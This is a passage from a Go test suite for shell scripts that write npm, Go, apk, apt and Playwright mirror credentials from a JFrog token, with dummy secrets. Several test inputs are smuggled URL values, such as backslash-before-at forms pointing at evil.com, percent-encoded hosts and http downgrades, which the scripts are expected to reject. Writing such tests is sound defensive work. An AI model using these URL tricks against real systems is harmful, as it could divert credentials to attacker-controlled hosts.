			"/run/secrets/jfrog_token", secretPath,
			"/tmp/", filepath.Join(dir, "")+string(os.PathSeparator),
		)
		rewritten := strings.NewReplacer(repl...).Replace(script)
		cmd := exec.Command("sh", "-eu", "-c", "umask 0022; "+rewritten)
		cmd.Env = append([]string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "TMPDIR=" + dir}, env...)
		var stdout, stderr strings.Builder
		cmd.Stdout = &stdout
		cmd.Stderr = &stderr
		err := cmd.Run()
		assertNoLeakedCredFiles(t, dir)
		return dir, stdout.String(), stderr.String(), err
	}

	t.Run("npm_behaviors", func(t *testing.T) {
		stub := `npm() { echo "UMASK=$(umask)"; if [ -n "${NPM_CONFIG_USERCONFIG:-}" ]; then echo "MODE=$(ls -ld "${NPM_CONFIG_USERCONFIG}" | cut -c1-10)"; echo "AUTH=$(cat "${NPM_CONFIG_USERCONFIG}")"; else echo "NOAUTH"; fi; echo "REG=${NPM_CONFIG_REGISTRY}"; }`
		cases := []struct {
			name       string
			reg        string
			secret     *string
			wantErrMsg string
			wantOut    []string
		}{
			{"private_with_token", "https://jfrog.corp/npm", strPtr("s3cr3t\n"), "", []string{"UMASK=0022", "MODE=-rw-------", "AUTH=//jfrog.corp/npm/:_authToken=s3cr3t"}},
			{"at_sign_in_path_allowed", "https://jfrog.corp/artifactory/api/npm/@org-virtual/", strPtr("s3cr3t\n"), "", []string{"UMASK=0022", "MODE=-rw-------", "AUTH=//jfrog.corp/artifactory/api/npm/@org-virtual/:_authToken=s3cr3t"}},
			{"uppercase_and_default_port_normalized", "https://JFROG.CORP:443/npm", strPtr("s3cr3t\n"), "", []string{"UMASK=0022", "AUTH=//jfrog.corp/npm/:_authToken=s3cr3t", "REG=https://jfrog.corp/npm/"}},
			{"query_rejected", "https://jfrog.corp/npm?foo=bar", strPtr("s3cr3t\n"), "must not contain query strings or fragments", nil},
			{"fragment_rejected", "https://jfrog.corp/npm#frag", strPtr("s3cr3t\n"), "must not contain query strings or fragments", nil},
			{"backslash_bypass_rejected", `https://registry.npmjs.org\npm`, strPtr("s3cr3t\n"), "must not contain backslashes", nil},
			{"pct_encoded_public_host_skips_auth", "https://%72egistry.npmjs.org/", strPtr("s3cr3t\n"), "", []string{"UMASK=0022", "NOAUTH"}},
			{"pct_encoded_trailing_dot_public_host_skips_auth", "https://registry.npmjs.org%2e/", strPtr("s3cr3t\n"), "", []string{"UMASK=0022", "NOAUTH"}},
			{"http_with_token_rejected", "http://jfrog.corp/npm/", strPtr("s3cr3t\n"), "authenticated NPM_CONFIG_REGISTRY must use https://", nil},
			{"public_trailing_dot_skips_auth", "https://REGISTRY.NPMJS.ORG./", strPtr("s3cr3t\n"), "", []string{"UMASK=0022", "NOAUTH"}},
			{"crlf_only_secret_skips_auth", "https://jfrog.corp/npm/", strPtr("\r\n"), "", []string{"UMASK=0022", "NOAUTH"}},
			{"multiline_token_rejected", "https://jfrog.corp/npm/", strPtr("tok1\ntok2\n"), "jfrog_token must not contain whitespace", nil},
			{"whitespace_secret_rejected", "https://jfrog.corp/npm/", strPtr("  \n"), "jfrog_token must not contain whitespace", nil},
			{"inline_creds_rejected", "https://u:p@jfrog.corp/npm/", nil, "must not contain embedded credentials", nil},
			{"empty_userinfo_at_rejected", "https://@jfrog.corp/npm/", nil, "must not contain embedded credentials", nil},
			{"empty_userinfo_colon_at_rejected", "https://:@jfrog.corp/npm/", nil, "must not contain embedded credentials", nil},
			{"single_slash_empty_userinfo_rejected", "https:/@jfrog.corp/", nil, "with a non-empty host", nil},
			{"single_slash_colon_at_rejected", "https:/:@jfrog.corp/", nil, "with a non-empty host", nil},
			{"triple_slash_no_at_rejected", "https:///jfrog.corp/", nil, "with a non-empty host", nil},
			{"triple_slash_at_rejected", "https:///@jfrog.corp/", nil, "with a non-empty host", nil},
			{"path_whitespace_rejected", "https://jfrog.corp/npm repo/", nil, "must not contain whitespace", nil},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				_, out, errOut, err := runInTmp(t, stub+"\n"+npmScript, []string{"NPM_CONFIG_REGISTRY=" + tc.reg}, tc.secret)
				if tc.wantErrMsg != "" {
					if err == nil {
						t.Fatalf("expected error containing %q, got nil (out=%q err=%q)", tc.wantErrMsg, out, errOut)
					}
					if !strings.Contains(errOut, tc.wantErrMsg) {
						t.Fatalf("stderr %q missing %q", errOut, tc.wantErrMsg)
					}
					return
				}
				if err != nil {
					t.Fatalf("unexpected error: %v (out=%q err=%q)", err, out, errOut)
				}
				for _, want := range tc.wantOut {
					if !strings.Contains(out, want) {
						t.Fatalf("output %q missing %q", out, want)
					}
				}
			})
		}
	})

	t.Run("go_behaviors", func(t *testing.T) {
		stub := `go() { echo "UMASK=$(umask)"; if [ -n "${NETRC:-}" ]; then echo "MODE=$(ls -ld "${NETRC}" | cut -c1-10)"; echo "NETRC_BEGIN"; cat "${NETRC}"; echo "NETRC_END"; else echo "NONETRC"; fi; }`
		cases := []struct {
			name       string
			goproxy    string
			user       string
			secret     *string
			wantErrMsg string
			want       []string
			notWant    []string
			wantCnt    map[string]int
		}{
			{
				name:    "comma_pipe_dedup_port_preserved_skip_public_trailing_dot",
				goproxy: "https://proxy.golang.org.,HTTPS://JFROG.CORP:8443/go@v1|https://jfrog.corp:8443/go2|https://[2001:db8::1]:9443/go|https://[2001:db8::1]:9443/go2,direct",
				user:    "ci-bot",
				secret:  strPtr("tok&123\n"),
				want: []string{
					"UMASK=0022",
					"MODE=-rw-------",
					"machine jfrog.corp:8443 login ci-bot password tok&123",
					"machine [2001:db8::1]:9443 login ci-bot password tok&123",
				},
				wantCnt: map[string]int{
					"machine jfrog.corp:8443 login ci-bot password tok&123":    1,
					"machine [2001:db8::1]:9443 login ci-bot password tok&123": 1,
				},
				notWant: []string{"proxy.golang.org", "sum.golang.org"},
			},
			{
				name:    "no_secret_skips_netrc",
				goproxy: "https://jfrog.corp/go",
				user:    "ci-bot",
				secret:  nil,
				want:    []string{"NONETRC"},
			},
			{
				name:       "uppercase_https_inline_creds_rejected",
				goproxy:    "HTTPS://u:p@jfrog.corp/go",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "uppercase_http_inline_creds_rejected",
				goproxy:    "HTTP://u:p@jfrog.corp/go",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "second_entry_inline_creds_rejected",
				goproxy:    "https://jfrog.corp/go|https://u:p@jfrog2.corp/go",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "triple_slash_rejected",
				goproxy:    "https:///jfrog.corp/go",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must include a non-empty host",
			},
			{
				name:       "http_after_https_same_host_rejected",
				goproxy:    "https://jfrog.corp/go|http://jfrog.corp/go",
				user:       "ci-bot",
				secret:     strPtr("tok\n"),
				wantErrMsg: "authenticated GOPROXY must use https://",
			},
			{
				name:       "http_with_token_rejected",
				goproxy:    "http://jfrog.corp/go",
				user:       "ci-bot",
				secret:     strPtr("tok\n"),
				wantErrMsg: "authenticated GOPROXY must use https://",
			},
			{
				name:       "empty_user_rejected",
				goproxy:    "https://jfrog.corp/go",
				user:       "",
				secret:     strPtr("tok\n"),
				wantErrMsg: "JFROG_USER must not be empty",
			},
			{
				name:       "whitespace_user_rejected",
				goproxy:    "https://jfrog.corp/go",
				user:       "ci bot",
				secret:     strPtr("tok\n"),
				wantErrMsg: "JFROG_USER must not contain whitespace",
			},
			{
				name:       "whitespace_tok_rejected",
				goproxy:    "https://jfrog.corp/go",
				user:       "ci-bot",
				secret:     strPtr("tok 1\n"),
				wantErrMsg: "jfrog_token must not contain whitespace",
			},
			{
				name:       "multiline_token_rejected",
				goproxy:    "https://jfrog.corp/go",
				user:       "ci-bot",
				secret:     strPtr("tok1\ntok2\n"),
				wantErrMsg: "jfrog_token must not contain whitespace",
			},
			{
				name:       "whitespace_authority_rejected",
				goproxy:    "https://jfrog.corp\n/go",
				user:       "ci-bot",
				secret:     strPtr("tok\n"),
				wantErrMsg: "GOPROXY must not contain whitespace",
			},
			{
				name:    "crlf_only_secret_skips_auth",
				goproxy: "https://jfrog.corp/go",
				user:    "ci-bot",
				secret:  strPtr("\r\n"),
				want:    []string{"NONETRC"},
			},
			{
				name:       "inline_creds_rejected",
				goproxy:    "https://u:p@jfrog.corp/go",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "empty_userinfo_at_rejected",
				goproxy:    "https://@jfrog.corp/go",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "empty_userinfo_colon_at_rejected",
				goproxy:    "https://:@jfrog.corp/go",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "backslash_before_at_rejected",
				goproxy:    `https://jfrog.corp\@evil.com/go`,
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must not contain embedded credentials",
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				env := []string{"GOPROXY=" + tc.goproxy, "GOSUMDB=off", "JFROG_USER=" + tc.user}
				_, out, errOut, err := runInTmp(t, stub+"\n"+goScript, env, tc.secret)
				if tc.wantErrMsg != "" {
					if err == nil {
						t.Fatalf("expected error containing %q, got nil (out=%q err=%q)", tc.wantErrMsg, out, errOut)
					}
					if !strings.Contains(errOut, tc.wantErrMsg) {
						t.Fatalf("stderr %q missing %q", errOut, tc.wantErrMsg)
					}
					return
				}
				if err != nil {
					t.Fatalf("unexpected error: %v (out=%q err=%q)", err, out, errOut)
				}
				for _, w := range tc.want {
					if !strings.Contains(out, w) {
						t.Errorf("output %q missing %q", out, w)
					}
				}
				for line, wantN := range tc.wantCnt {
					if gotN := strings.Count(out, line); gotN != wantN {
						t.Errorf("output count for %q = %d, want %d\n%s", line, gotN, wantN, out)
					}
				}
				for _, nw := range tc.notWant {
					if strings.Contains(out, nw) {
						t.Errorf("output %q unexpectedly contained %q", out, nw)
					}
				}
			})
		}
	})

	t.Run("apk_behaviors", func(t *testing.T) {
		stub := `apk() { if [ "$1" = "--repositories-file" ]; then echo "UMASK=$(umask)"; echo "MODE=$(ls -ld "$2" | cut -c1-10)"; cat "$2"; if [ -n "${NETRC:-}" ]; then echo "NETRC_MODE=$(ls -ld "${NETRC}" | cut -c1-10)"; cat "${NETRC}"; else echo "NONETRC"; fi; else echo "DEFAULT_APK"; fi; }`
		cases := []struct {
			name       string
			mirror     string
			user       string
			secret     *string
			wantErrMsg string
			want       []string
			notWant    []string
		}{
			{
				name:    "netrc_auth_and_single_pass_credential_free_repos",
				mirror:  "https://jfrog.corp:8443/http://dl-cdn.alpinelinux.org/alpine",
				user:    "ci+bot",
				secret:  strPtr("a&b|c:@/%+=\n"),
				want:    []string{"https://jfrog.corp:8443/http://dl-cdn.alpinelinux.org/alpine/v3.24/main", "NETRC_MODE=-rw-------", "machine jfrog.corp login ci+bot password a&b|c:@/%+="},
				notWant: []string{"ci+bot:", "a&b|c:@/%+=@"},
			},
			{
				name:    "at_sign_in_path_allowed",
				mirror:  "https://jfrog.corp/alpine/@team",
				user:    "ci-bot",
				secret:  strPtr("s3cr3t\n"),
				want:    []string{"https://jfrog.corp/alpine/@team/v3.24/main", "NETRC_MODE=-rw-------", "machine jfrog.corp login ci-bot password s3cr3t"},
				notWant: []string{"ci-bot:s3cr3t@"},
			},
			{
				name:       "http_with_token_rejected",
				mirror:     "http://jfrog.corp/alpine",
				user:       "ci-bot",
				secret:     strPtr("s3cr3t\n"),
				wantErrMsg: "authenticated APK_MIRROR must use https://",
			},
			{
				name:       "multiline_token_rejected",
				mirror:     "https://jfrog.corp/alpine",
				user:       "ci-bot",
				secret:     strPtr("tok1\ntok2\n"),
				wantErrMsg: "jfrog_token must not contain whitespace",
			},
			{
				name:    "public_trailing_dot_skips_auth",
				mirror:  "https://dl-cdn.alpinelinux.org./alpine",
				user:    "ci-bot",
				secret:  strPtr("s3cr3t\n"),
				want:    []string{"https://dl-cdn.alpinelinux.org./alpine/v3.24/main", "NONETRC"},
				notWant: []string{"s3cr3t"},
			},
			{
				name:       "path_whitespace_rejected",
				mirror:     "https://jfrog.corp/my alpine",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "APK_MIRROR must not contain whitespace",
			},
			{
				name:       "inline_creds_rejected",
				mirror:     "https://u:p@jfrog.corp/alpine",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "empty_userinfo_at_rejected",
				mirror:     "https://@jfrog.corp/alpine",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "empty_userinfo_colon_at_rejected",
				mirror:     "https://:@jfrog.corp/alpine",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "backslash_before_at_rejected",
				mirror:     `https://jfrog.corp\@evil.com/alpine`,
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:    "crlf_only_secret_skips_auth",
				mirror:  "https://jfrog.corp/alpine",
				user:    "ci-bot",
				secret:  strPtr("\r\n"),
				want:    []string{"https://jfrog.corp/alpine/v3.24/main", "NONETRC"},
				notWant: []string{"machine "},
			},
			{
				name:       "triple_slash_rejected",
				mirror:     "https:///jfrog.corp/alpine",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must include a non-empty host",
			},
			{
				name:       "hostless_port_rejected",
				mirror:     "https://:8443/alpine",
				user:       "ci-bot",
				secret:     nil,
				wantErrMsg: "must include a non-empty host",
			},
			{
				name:       "double_scheme_rejected",
				mirror:     "http://https://jfrog.corp/alpine",
				user:       "ci-bot",
				secret:     strPtr("s3cr3t\n"),
				wantErrMsg: "authenticated APK_MIRROR must use https://",
			},
			{
				name:       "empty_user_rejected",
				mirror:     "https://jfrog.corp/alpine",
				user:       "",
				secret:     strPtr("s3cr3t\n"),
				wantErrMsg: "JFROG_USER must not be empty",
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				reposDir := t.TempDir()
				repos := filepath.Join(reposDir, "repositories")
				if err := os.WriteFile(repos, []byte("https://dl-cdn.alpinelinux.org/alpine/v3.24/main\n"), 0o644); err != nil {
					t.Fatal(err)
				}
				env := []string{"BINARY=generator", "APK_MIRROR=" + tc.mirror, "JFROG_USER=" + tc.user}
				_, out, errOut, err := runInTmp(t, stub+"\n"+apkScript, env, tc.secret, "/etc/apk/repositories", repos)
				if tc.wantErrMsg != "" {
					if err == nil {
						t.Fatalf("expected error containing %q, got nil (out=%q err=%q)", tc.wantErrMsg, out, errOut)
					}
					if !strings.Contains(errOut, tc.wantErrMsg) {
						t.Fatalf("stderr %q missing %q", errOut, tc.wantErrMsg)
					}
					return
				}
				if err != nil {
					t.Fatalf("unexpected error: %v (out=%q err=%q)", err, out, errOut)
				}
				for _, w := range tc.want {
					if !strings.Contains(out, w) {
						t.Fatalf("output %q missing %q", out, w)
					}
				}
				for _, nw := range tc.notWant {
					if strings.Contains(out, nw) {
						t.Fatalf("output %q unexpectedly contained %q", out, nw)
					}
				}
				if tc.mirror != "" && strings.Contains(out, "DEFAULT_APK") {
					t.Fatalf("unexpected bare apk call (DEFAULT_APK) when APK_MIRROR=%q: %q", tc.mirror, out)
				}
				if !strings.Contains(out, "MODE=-rw-------") || !strings.Contains(out, "UMASK=0022") {
					t.Fatalf("expected MODE=-rw------- and UMASK=0022 in %q", out)
				}
			})
		}
	})

	t.Run("apt_behaviors", func(t *testing.T) {
		cases := []struct {
			name       string
			mirror     string
			sec        string
			user       string
			secret     *string
			wantErrMsg string
			wantAuth   []string
			wantCnt    map[string]int
			notAuth    []string
			wantSrc    []string
		}{
			{
				name:    "default_empty_trap_clean",
				mirror:  "",
				sec:     "",
				user:    "ci-bot",
				secret:  nil,
				wantSrc: []string{"https://deb.debian.org/debian"},
			},
			{
				name:       "sec_without_mirror_rejected",
				mirror:     "",
				sec:        "https://sec.corp/debian-security",
				user:       "ci-bot",
				wantErrMsg: "APT_SECURITY_MIRROR requires APT_MIRROR to be set",
			},
			{
				name:     "single_pass_upstream_sec_and_port_preserved",
				mirror:   "https://jfrog.corp:8443/debian/@team",
				sec:      "http://deb.debian.org/debian-security",
				user:     "ci-bot",
				secret:   strPtr("s3cr3t\n"),
				wantAuth: []string{"UMASK=0022", "MODE=-rw-------", "machine jfrog.corp:8443 login ci-bot password s3cr3t"},
				wantCnt:  map[string]int{"machine jfrog.corp:8443 login ci-bot password s3cr3t": 1},
				notAuth:  []string{"deb.debian.org"},
				wantSrc:  []string{"URIs: https://jfrog.corp:8443/debian/@team\n", "URIs: http://deb.debian.org/debian-security\n"},
			},
			{
				name:    "dedup_same_authority_and_ipv6",
				mirror:  "https://[2001:db8::1]:8443/debian",
				sec:     "https://[2001:db8::1]:8443/debian-security",
				user:    "ci-bot",
				secret:  strPtr("s3cr3t\n"),
				wantCnt: map[string]int{"machine [2001:db8::1]:8443 login ci-bot password s3cr3t": 1},
			},
			{
				name:       "http_mirror_with_token_rejected",
				mirror:     "http://jfrog.corp/debian",
				user:       "ci-bot",
				secret:     strPtr("s3cr3t\n"),
				wantErrMsg: "authenticated APT_MIRROR/APT_SECURITY_MIRROR must use https://",
			},
			{
				name:       "http_sec_with_https_mirror_and_token_rejected",
				mirror:     "https://jfrog.corp/debian",
				sec:        "http://sec.corp/debian-security",
				user:       "ci-bot",
				secret:     strPtr("s3cr3t\n"),
				wantErrMsg: "authenticated APT_MIRROR/APT_SECURITY_MIRROR must use https://",
			},
			{
				name:       "inline_creds_mirror_rejected",
				mirror:     "https://u:p@jfrog.corp/debian",
				user:       "ci-bot",
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "empty_userinfo_at_mirror_rejected",
				mirror:     "https://@jfrog.corp/debian",
				user:       "ci-bot",
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "empty_userinfo_colon_at_mirror_rejected",
				mirror:     "https://:@jfrog.corp/debian",
				user:       "ci-bot",
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "backslash_before_at_mirror_rejected",
				mirror:     `https://jfrog.corp\@evil.com/debian`,
				user:       "ci-bot",
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "inline_creds_sec_rejected",
				mirror:     "https://jfrog.corp/debian",
				sec:        "https://u:p@sec.corp/debian-security",
				user:       "ci-bot",
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "triple_slash_mirror_rejected",
				mirror:     "https:///jfrog.corp/debian",
				user:       "ci-bot",
				wantErrMsg: "must include a non-empty host",
			},
			{
				name:       "triple_slash_sec_rejected",
				mirror:     "https://jfrog.corp/debian",
				sec:        "https:///sec.corp/debian-security",
				user:       "ci-bot",
				wantErrMsg: "must include a non-empty host",
			},
			{
				name:       "hostless_port_mirror_rejected",
				mirror:     "https://:8443/debian",
				user:       "ci-bot",
				wantErrMsg: "must include a non-empty host",
			},
			{
				name:       "hostless_port_sec_rejected",
				mirror:     "https://jfrog.corp/debian",
				sec:        "https://:8443/debian-security",
				user:       "ci-bot",
				wantErrMsg: "must include a non-empty host",
			},
			{
				name:       "double_scheme_mirror_rejected",
				mirror:     "http://https://jfrog.corp/debian",
				user:       "ci-bot",
				secret:     strPtr("s3cr3t\n"),
				wantErrMsg: "authenticated APT_MIRROR/APT_SECURITY_MIRROR must use https://",
			},
			{
				name:       "path_whitespace_rejected",
				mirror:     "https://jfrog.corp/my debian",
				user:       "ci-bot",
				wantErrMsg: "must not contain whitespace",
			},
			{
				name:       "sec_whitespace_rejected",
				mirror:     "https://jfrog.corp/debian",
				sec:        "https://sec.corp/my debian-security",
				user:       "ci-bot",
				wantErrMsg: "must not contain whitespace",
			},
			{
				name:       "multiline_token_rejected",
				mirror:     "https://jfrog.corp/debian",
				user:       "ci-bot",
				secret:     strPtr("tok1\ntok2\n"),
				wantErrMsg: "jfrog_token must not contain whitespace",
			},
			{
				name:    "public_trailing_dot_skips_auth",
				mirror:  "https://deb.debian.org./debian",
				sec:     "https://security.debian.org./debian-security",
				user:    "ci-bot",
				secret:  strPtr("s3cr3t\n"),
				notAuth: []string{"machine "},
			},
			{
				name:    "crlf_only_secret_skips_auth",
				mirror:  "https://jfrog.corp/debian",
				user:    "ci-bot",
				secret:  strPtr("\r\n"),
				notAuth: []string{"machine "},
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				aptRoot := t.TempDir()
				aptDir := filepath.Join(aptRoot, "etc-apt")
				if err := os.MkdirAll(filepath.Join(aptDir, "sources.list.d"), 0o755); err != nil {
					t.Fatal(err)
				}
				sources := filepath.Join(aptDir, "sources.list.d", "debian.sources")
				if err := os.WriteFile(sources, []byte("URIs: https://deb.debian.org/debian\nURIs: https://deb.debian.org/debian-security\n"), 0o644); err != nil {
					t.Fatal(err)
				}
				authConf := filepath.Join(aptDir, "auth.conf.d", "jfrog.conf")
				binDir := filepath.Join(aptRoot, "bin")
				if err := os.MkdirAll(binDir, 0o755); err != nil {
					t.Fatal(err)
				}
				aptStub := "#!/bin/sh\necho \"APT_ARGS=$*\"\nif [ \"$*\" = \"-o Acquire::https::CaInfo=/tmp/bootstrap-ca.crt update\" ]; then echo \"UMASK=$(umask)\"; if [ -f \"" + authConf + "\" ]; then echo \"MODE=$(ls -ld \"" + authConf + "\" | cut -c1-10)\"; cat \"" + authConf + "\"; fi; fi\n"
				if err := os.WriteFile(filepath.Join(binDir, "apt-get"), []byte(aptStub), 0o755); err != nil {
					t.Fatal(err)
				}
				env := []string{
					"PATH=" + binDir + string(os.PathListSeparator) + os.Getenv("PATH"),
					"APT_MIRROR=" + tc.mirror,
					"APT_SECURITY_MIRROR=" + tc.sec,
					"JFROG_USER=" + tc.user,
				}
				_, out, errOut, err := runInTmp(t, aptScript, env, tc.secret,
					"/tmp/bootstrap-ca.crt", "/tmp/bootstrap-ca.crt",
					"/etc/apt", aptDir,
					"/var/lib/apt/lists/*", filepath.Join(aptRoot, "lists-unused"),
				)
				assertNoLeakedCredFiles(t, aptRoot)
				if tc.wantErrMsg != "" {
					if err == nil {
						t.Fatalf("expected error containing %q, got nil (out=%q err=%q)", tc.wantErrMsg, out, errOut)
					}
					if !strings.Contains(errOut, tc.wantErrMsg) {
						t.Fatalf("stderr %q missing %q", errOut, tc.wantErrMsg)
					}
					return
				}
				if err != nil {
					t.Fatalf("unexpected error: %v (out=%q err=%q)", err, out, errOut)
				}
				if tc.mirror == "" && errOut != "" {
					t.Fatalf("expected empty stderr on default APT_MIRROR=\"\", got %q", errOut)
				}
				var aptLines []string
				for _, line := range strings.Split(out, "\n") {
					if strings.HasPrefix(line, "APT_ARGS=") {
						aptLines = append(aptLines, line)
					}
				}
				if len(aptLines) != 3 {
					t.Fatalf("expected 3 APT_ARGS= lines, got %d:\n%s", len(aptLines), out)
				}
				const caOpt = "APT_ARGS=-o Acquire::https::CaInfo=/tmp/bootstrap-ca.crt "
				if aptLines[0] != caOpt+"update" {
					t.Errorf("apt step 0 = %q, want %q", aptLines[0], caOpt+"update")
				}
				if !strings.HasPrefix(aptLines[1], caOpt+"upgrade ") {
					t.Errorf("apt step 1 = %q, want prefix %q", aptLines[1], caOpt+"upgrade ")
				}
				if !strings.HasPrefix(aptLines[2], caOpt+"install ") {
					t.Errorf("apt step 2 = %q, want prefix %q", aptLines[2], caOpt+"install ")
				}
				for _, w := range tc.wantAuth {
					if !strings.Contains(out, w) {
						t.Errorf("apt auth output %q missing %q", out, w)
					}
				}
				for line, wantN := range tc.wantCnt {
					if gotN := strings.Count(out, line); gotN != wantN {
						t.Errorf("apt auth count for %q = %d, want %d\n%s", line, gotN, wantN, out)
					}
				}
				for _, nw := range tc.notAuth {
					if strings.Contains(out, nw) {
						t.Errorf("apt auth output %q unexpectedly contained %q", out, nw)
					}
				}
				gotSrc, err := os.ReadFile(sources)
				if err != nil {
					t.Fatal(err)
				}
				for _, ws := range tc.wantSrc {
					if !strings.Contains(string(gotSrc), ws) {
						t.Errorf("sources %q missing %q", string(gotSrc), ws)
					}
				}
			})
		}
	})

	t.Run("playwright_apt_behaviors", func(t *testing.T) {
		cases := []struct {
			name       string
			mirror     string
			sec        string
			pwHost     string
			user       string
			secret     *string
			failNode   bool
			wantErr    bool
			wantErrMsg string
			wantAuth   []string
		}{
			{
				name:     "authenticated_mirror_restores_umask_and_mode_0600",
				mirror:   "https://jfrog.corp:8443/debian",
				sec:      "https://jfrog.corp:8443/debian-security",
				pwHost:   "https://jfrog.corp/playwright/@org",
				user:     "ci-bot",
				secret:   strPtr("s3cr3t\n"),
				wantAuth: []string{"UMASK=0022", "MODE=-rw-------", "PW_HOST=https://jfrog.corp/playwright/@org", "machine jfrog.corp:8443 login ci-bot password s3cr3t"},
			},
			{
				name:     "no_secret_forwards_pw_host",
				mirror:   "https://jfrog.corp/debian",
				pwHost:   "https://jfrog.corp/playwright",
				user:     "ci-bot",
				secret:   nil,
				wantAuth: []string{"UMASK=0022", "PW_HOST=https://jfrog.corp/playwright"},
			},
			{
				name:     "http_pw_host_unauthenticated_allowed",
				mirror:   "",
				pwHost:   "http://jfrog.corp/playwright",
				user:     "ci-bot",
				secret:   nil,
				wantAuth: []string{"UMASK=0022", "PW_HOST=http://jfrog.corp/playwright"},
			},
			{
				name:     "node_failure_cleans_up_jfrog_conf",
				mirror:   "https://jfrog.corp/debian",
				user:     "ci-bot",
				secret:   strPtr("s3cr3t\n"),
				failNode: true,
				wantErr:  true,
			},
			{
				name:       "pw_host_inline_creds_rejected",
				pwHost:     "https://u:p@jfrog.corp/playwright",
				user:       "ci-bot",
				wantErrMsg: "PLAYWRIGHT_DOWNLOAD_HOST must not contain embedded credentials",
			},
			{
				name:       "pw_host_empty_userinfo_at_rejected",
				pwHost:     "https://@jfrog.corp/playwright",
				user:       "ci-bot",
				wantErrMsg: "PLAYWRIGHT_DOWNLOAD_HOST must not contain embedded credentials",
			},
			{
				name:       "pw_host_empty_userinfo_colon_at_rejected",
				pwHost:     "https://:@jfrog.corp/playwright",
				user:       "ci-bot",
				wantErrMsg: "PLAYWRIGHT_DOWNLOAD_HOST must not contain embedded credentials",
			},
			{
				name:       "pw_host_backslash_rejected",
				pwHost:     `https://jfrog.corp\@evil.com`,
				user:       "ci-bot",
				wantErrMsg: "PLAYWRIGHT_DOWNLOAD_HOST must not contain backslashes",
			},
			{
				name:       "pw_host_uppercase_inline_creds_rejected",
				pwHost:     "HTTPS://u:p@jfrog.corp/playwright",
				user:       "ci-bot",
				wantErrMsg: "PLAYWRIGHT_DOWNLOAD_HOST must not contain embedded credentials",
			},
			{
				name:       "pw_host_single_slash_empty_userinfo_rejected",
				pwHost:     "https:/@jfrog.corp/playwright",
				user:       "ci-bot",
				wantErrMsg: "with a non-empty host",
			},
			{
				name:       "pw_host_single_slash_colon_at_rejected",
				pwHost:     "https:/:@jfrog.corp/playwright",
				user:       "ci-bot",
				wantErrMsg: "with a non-empty host",
			},
			{
				name:       "pw_host_triple_slash_no_at_rejected",
				pwHost:     "https:///jfrog.corp/playwright",
				user:       "ci-bot",
				wantErrMsg: "with a non-empty host",
			},
			{
				name:       "pw_host_leading_space_rejected",
				pwHost:     " https://jfrog.corp/playwright",
				user:       "ci-bot",
				wantErrMsg: "PLAYWRIGHT_DOWNLOAD_HOST must not contain whitespace",
			},
			{
				name:       "pw_host_ftp_scheme_rejected",
				pwHost:     "ftp://jfrog.corp/playwright",
				user:       "ci-bot",
				wantErrMsg: "with a non-empty host",
			},
			{
				name:       "inline_creds_mirror_rejected",
				mirror:     "https://u:p@jfrog.corp/debian",
				user:       "ci-bot",
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "empty_userinfo_at_mirror_rejected",
				mirror:     "https://@jfrog.corp/debian",
				user:       "ci-bot",
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "empty_userinfo_colon_at_mirror_rejected",
				mirror:     "https://:@jfrog.corp/debian",
				user:       "ci-bot",
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "backslash_before_at_mirror_rejected",
				mirror:     `https://jfrog.corp\@evil.com/debian`,
				user:       "ci-bot",
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "inline_creds_sec_rejected",
				mirror:     "https://jfrog.corp/debian",
				sec:        "https://u:p@sec.corp/debian-security",
				user:       "ci-bot",
				wantErrMsg: "must not contain embedded credentials",
			},
			{
				name:       "http_mirror_with_token_rejected",
				mirror:     "http://jfrog.corp/debian",
				user:       "ci-bot",
				secret:     strPtr("s3cr3t\n"),
				wantErrMsg: "authenticated APT_MIRROR/APT_SECURITY_MIRROR must use https://",
			},
			{
				name:       "sec_without_mirror_rejected",
				sec:        "https://sec.corp/debian-security",
				user:       "ci-bot",
				wantErrMsg: "APT_SECURITY_MIRROR requires APT_MIRROR to be set",
			},
			{
				name:       "sec_whitespace_rejected",
				mirror:     "https://jfrog.corp/debian",
				sec:        "https://sec.corp/my security",
				user:       "ci-bot",
				wantErrMsg: "must not contain whitespace",
			},
			{
				name:       "http_sec_with_https_mirror_and_token_rejected",
				mirror:     "https://jfrog.corp/debian",
				sec:        "http://sec.corp/debian-security",
				user:       "ci-bot",
				secret:     strPtr("s3cr3t\n"),
				wantErrMsg: "authenticated APT_MIRROR/APT_SECURITY_MIRROR must use https://",
			},
			{
				name:       "empty_user_rejected",
				mirror:     "https://jfrog.corp/debian",
				user:       "",
				secret:     strPtr("s3cr3t\n"),
